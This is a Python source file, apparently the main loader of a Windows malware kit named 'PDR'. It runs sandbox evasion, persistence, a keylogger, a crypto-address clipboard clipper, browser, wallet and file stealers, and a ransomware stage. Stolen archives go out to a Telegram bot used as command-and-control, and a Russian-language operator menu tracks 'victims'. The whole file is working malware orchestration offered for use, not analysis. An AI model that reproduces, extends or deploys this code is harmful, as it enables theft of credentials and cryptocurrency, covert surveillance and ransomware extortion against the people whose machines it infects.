import os
import sys
import json
import time
import shutil
import random
import zipfile
import threading
import traceback
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from core.sysinfo import sysinfo
from core.stealth import is_sandboxed, sleep_jitter, hide_dir
from core.crypto import aes_encrypt
from core.exfil import send_zip
from modules import browsers, wallets, grabber, clipper, keylogger, persistence, ransomware

ROOT = Path(__file__).resolve().parent
CONFIG = json.loads((ROOT / "config.json").read_text(encoding="utf-8"))

BOT_TOKEN  = CONFIG["bot_token"]
ADMIN_ID   = CONFIG["admin_id"]
C2_CHAT_ID = CONFIG.get("c2_chat_id") or ADMIN_ID
INTERVAL   = CONFIG.get("collection_interval_min", 15) * 60
MAX_MB     = CONFIG.get("exfil_max_mb", 49)
WORK       = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / f"pdr_{os.getpid()}"

# ============================================================
#  STEALER LOOP
# ============================================================
def _zip_dir(zip_path: Path, src: Path):
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in src.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(src))

def collect_once() -> Path | None:
    WORK.mkdir(parents=True, exist_ok=True)
    info = sysinfo()
    try: browsers.collect()
    except Exception: pass
    try: wallets.collect(WORK)
    except Exception: pass
    try: grabber.collect(WORK)
    except Exception: pass
    (WORK / "system.json").write_text(json.dumps(info, indent=2), encoding="utf-8")
    zip_path = WORK / f"pdr_{info['hwid']}_{int(time.time())}.zip"
    _zip_dir(zip_path, WORK)
    return zip_path

def stealer_loop():
    sleep_jitter(3, 8)
    first = True
    while True:
        try:
            if not first:
                shutil.rmtree(WORK, ignore_errors=True)
            first = False
            zip_path = collect_once()
            if zip_path and zip_path.exists():
                send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hwid"], zip_path, MAX_MB)
                zip_path.unlink(missing_ok=True)
            shutil.rmtree(WORK, ignore_errors=True)
        except Exception:
            pass
        time.sleep(INTERVAL + random.randint(0, 120))

# ============================================================
#  BOT (in same process, separate thread)
# ============================================================
def bot_thread():
    try:
        import telebot
        from telebot import types
    except Exception:
        return

    bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
    STATE = {
        "clipper":      bool(CONFIG.get("clipper", {}).get("enabled")),
        "keylogger":    True,
        "ransom":       bool(CONFIG.get("ransom", {}).get("enabled")),
        "collection":   True,
        "interval_min": CONFIG.get("collection_interval_min", 15),
        "addresses":    CONFIG.get("clipper", {}).get("addresses", {}),
        "victims":      {},
    }

    def is_admin(msg): return msg.from_user and msg.from_user.id == ADMIN_ID

    def main_menu():
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🟢 Статус", callback_data="status"),
            types.InlineKeyboardButton("👥 Жертвы", callback_data="victims"),
        )
        kb.add(
            types.InlineKeyboardButton(f"📦 Сбор: {'ON' if STATE['collection'] else 'OFF'}", callback_data="toggle_collection"),
            types.InlineKeyboardButton(f"📝 Кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}", callback_data="toggle_keylogger"),
        )
        kb.add(
            types.InlineKeyboardButton(f"💰 Клиппер: {'ON' if STATE['clipper'] else 'OFF'}", callback_data="toggle_clipper"),
            types.InlineKeyboardButton(f"🔒 Шифр: {'ON' if STATE['ransom'] else 'OFF'}", callback_data="toggle_ransom"),
        )
        kb.add(
            types.InlineKeyboardButton("⚙️ Интервал", callback_data="interval_menu"),
            types.InlineKeyboardButton("💳 Адреса", callback_data="addresses"),
        )
        return kb

    def back_menu():
        kb = types.InlineKeyboardMarkup()
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        return kb

    @bot.message_handler(commands=["start"])
    def cmd_start(msg):
        if not is_admin(msg):
            bot.reply_to(msg, "⛔"); return
        bot.send_message(msg.chat.id,
            f"<b>PDR C2</b>\nжертв: <b>{len(STATE['victims'])}</b>",
            reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "menu")
    def cb_menu(c):
        bot.edit_message_text("выбери действие:", c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "status")
    def cb_status(c):
        txt = (f"<b>СТАТУС</b>\n"
               f"📦 сбор: {'ON' if STATE['collection'] else 'OFF'}\n"
               f"⏱ интервал: {STATE['interval_min']} мин\n"
               f"📝 кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}\n"
               f"💰 клиппер: {'ON' if STATE['clipper'] else 'OFF'}\n"
               f"🔒 шифр: {'ON' if STATE['ransom'] else 'OFF'}\n"
               f"👥 жертв: {len(STATE['victims'])}")
        bot.edit_message_text(txt, c.message.chat.id, c.message.message_id, reply_markup=back_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "victims")
    def cb_victims(c):
        if not STATE["victims"]:
            bot.edit_message_text("жертв пока нет.", c.message.chat.id, c.message.message_id, reply_markup=back_menu()); return
        kb = types.InlineKeyboardMarkup(row_width=1)
        for hwid, info in STATE["victims"].items():
            kb.add(types.InlineKeyboardButton(f"{hwid[:16]}… | {info.get('username','?')}", callback_data=f"victim_{hwid}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Жертвы ({len(STATE['victims'])})</b>", c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("victim_"))
    def cb_victim(c):
        hwid = c.data.split("_",1)[1]
        info = STATE["victims"].get(hwid, {})
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🔓 Расшифровать", callback_data=f"decrypt_{hwid}"),
            types.InlineKeyboardButton("🗑 Удалить", callback_data=f"drop_{hwid}"),
        )
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="victims"))
        bot.edit_message_text(f"<b>{hwid}</b>\nuser: {info.get('username','?')}\nos: {info.get('os','?')}", c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_"))
    def cb_toggle(c):
        k = c.data[len("toggle_"):]
        if k in STATE and isinstance(STATE[k], bool):
            STATE[k] = not STATE[k]
        bot.edit_message_text("обновлено.", c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "interval_menu")
    def cb_int(c):
        kb = types.InlineKeyboardMarkup(row_width=4)
        for m in (1,5,15,30,60,120,240):
            kb.add(types.InlineKeyboardButton(f"{m}м", callback_data=f"set_interval_{m}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text("интервал:", c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("set_interval_"))
    def cb_set_int(c):
        STATE["interval_min"] = int(c.data.split("_")[-1])
        bot.edit_message_text(f"интервал = {STATE['interval_min']} мин", c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "addresses")
    def cb_addr(c):
        lines = "\n".join(f"<code>{k}</code>: {v}" for k,v in STATE["addresses"].items())
        kb = types.InlineKeyboardMarkup(row_width=2)
        for chain in STATE["addresses"]:
            kb.add(types.InlineKeyboardButton(f"✏️ {chain}", callback_data=f"edit_addr_{chain}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Адреса</b>\n{lines}", c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("edit_addr_"))
    def cb_edit(c):
        chain = c.data[len("edit_addr_"):]
        msg = bot.send_message(c.message.chat.id, f"новый адрес для <b>{chain}</b>:", reply_markup=types.ForceReply())
        bot.register_next_step_handler(msg, lambda m: _set_addr(m, chain))

    def _set_addr(m, chain):
        if not is_admin(m): return
        STATE["addresses"][chain] = m.text.strip()
        bot.reply_to(m, f"✅ {chain} = {STATE['addresses'][chain]}", reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data.startswith("decrypt_"))
    def cb_dec(c):
        bot.answer_callback_query(c.id, "нужен локальный запуск на жертве")

    @bot.callback_query_handler(func=lambda c: c.data.startswith("drop_"))
    def cb_drop(c):
        STATE["victims"].pop(c.data[len("drop_"):], None)
        bot.edit_message_text("удалён", c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.message_handler(content_types=["document"])
    def on_doc(msg):
        import re
        if msg.caption:
            m = re.search(r"hwid=([A-F0-9]+)", msg.caption)
            if m:
                hwid = m.group(1)
                STATE["victims"].setdefault(hwid, {
                    "username": "?",
                    "os": "?",
                    "time": time.strftime("%Y-%m-%d %H:%M:%S"),
                })
        try: bot.forward_message(ADMIN_ID, msg.chat.id, msg.message_id)
        except Exception: pass

    try:
        bot.infinity_polling(timeout=30, long_polling_timeout=30)
    except Exception:
        pass

# ============================================================
#  MAIN
# ============================================================
def start_persistent_modules():
    if CONFIG.get("clipper", {}).get("enabled"):
        try: clipper.Clipper(CONFIG["clipper"]["addresses"]).start()
        except Exception: pass
    try: keylogger.Keylogger(WORK / "keylog.txt").start()
    except Exception: pass

def start_ransomware():
    if not CONFIG.get("ransom", {}).get("enabled"): return
    try:
        from Crypto.Random import get_random_bytes
        master = get_random_bytes(32)
        (WORK / ".master").write_bytes(aes_encrypt(master))
        username = BOT_TOKEN.split(":")[0]
        ransomware.run(master, sysinfo()["hwid"], f"pdr_{username}_bot", WORK)
    except Exception: pass

def main():
    if is_sandboxed():
        sys.exit(0)

    WORK.mkdir(parents=True, exist_ok=True)
    hide_dir(WORK)

    try: persistence.install_all()
    except Exception: pass

    start_persistent_modules()

    marker = Path(os.getenv("LOCALAPPDATA", "C:\\")) / ".pdr_done"
    if not marker.exists():
        start_ransomware()
        marker.write_text("1")

    # bot in background
    threading.Thread(target=bot_thread, daemon=True).start()

    # stealer loop in foreground
    stealer_loop()

if __name__ == "__main__":
    main()
